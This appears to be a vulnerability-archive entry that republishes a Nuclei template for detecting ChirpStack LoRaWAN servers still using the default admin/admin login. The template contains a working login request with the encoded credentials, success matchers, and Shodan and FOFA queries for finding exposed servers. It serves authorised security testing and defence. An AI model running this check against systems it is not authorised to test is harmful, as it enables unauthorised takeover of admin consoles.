---
title: 'chirpstack-default-login: ChirpStack - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ChirpStack
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/chirpstack/chirpstack-default-login.yaml
biupoc_url: https://poc.biu.life/ti/RfkiXwuIkrnp4SB5MRRprEkDtc0wx2X8hGpKUKH09s7Oz7wCEnN0jOO_Oo_wp8IRvk4b2vGTAeGr6TbrMkCLsMU
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/chirpstack/chirpstack-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/chirpstack-default-login_26890
- https://www.chirpstack.io/docs/chirpstack/use/login.html
- https://s4e.io/tools/chirpstack-default-login-detection-scanner
- https://www.chirpstack.io/docs/chirpstack-gateway-os/guides/getting-started.html
- https://forum.chirpstack.io/t/login-in-raspberry-3-with-chirpsack-v4-os/22157
- https://www.chirpstack.io/docs/chirpstack-gateway-os/use/gateway-config.html
- https://learn.semtech.com/mod/book/view.php?id=223&chapterid=268
- https://forum.chirpstack.io/t/error-with-admin-login/15024
- https://gist.github.com/dudmuck/a2110100b1dcb780aa250ade220b36e1
---

# chirpstack-default-login: ChirpStack - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RfkiXwuIkrnp4SB5MRRprEkDtc0wx2X8hGpKUKH09s7Oz7wCEnN0jOO_Oo_wp8IRvk4b2vGTAeGr6TbrMkCLsMU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ChirpStack
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fresh ChirpStack installations use the default credentials (admin/admin), allowing attackers to easily access the admin console.

## PoC

```yaml
id: chirpstack-default-login

info:
  name: ChirpStack - Default Login
  author: t3l3machus
  severity: high
  description: |
    Fresh ChirpStack installations use the default credentials (admin/admin), allowing attackers to easily access the admin console.
  reference:
    - https://www.chirpstack.io/docs/chirpstack/use/login.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"ChirpStack LoRaWAN"
    fofa-query: title="ChirpStack LoRaWAN"
  tags: default-login,chirpstack,vuln

http:
  - raw:
      - |
        POST /api.InternalService/Login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/grpc-web-text
        Accept: application/grpc-web-text

        AAAAAA4KBWFkbWluEgVhZG1pbg==

      # AAAAAA4KBWFkbWluEgVhZG1pbg== is proto buffer encoded string for admin admin

    matchers:
      - type: dsl
        dsl:
          - "contains(content_type, 'application/grpc-web-text+proto')"
          - "status_code==200"
          - "contains(body, 'AAAAA')"
        condition: and
# digest: 4b0a00483046022100e2bf54416e7b4623c37b43f207f1f55eae87997489fbfe37a3f5794acedbcf8f022100a4b9f328cc4b1c88f8f440b5527b7c29789e8120a291e76cffcf01ab51b698f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chirpstack-default-login-chirpstack-default-login.yaml`](../../pocs/2025/2025_chirpstack-default-login-chirpstack-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/chirpstack/chirpstack-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/chirpstack/chirpstack-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/chirpstack-default-login_26890
- https://www.chirpstack.io/docs/chirpstack/use/login.html
- https://s4e.io/tools/chirpstack-default-login-detection-scanner
- https://www.chirpstack.io/docs/chirpstack-gateway-os/guides/getting-started.html
- https://forum.chirpstack.io/t/login-in-raspberry-3-with-chirpsack-v4-os/22157
- https://www.chirpstack.io/docs/chirpstack-gateway-os/use/gateway-config.html
- https://learn.semtech.com/mod/book/view.php?id=223&chapterid=268
- https://forum.chirpstack.io/t/error-with-admin-login/15024
- https://gist.github.com/dudmuck/a2110100b1dcb780aa250ade220b36e1
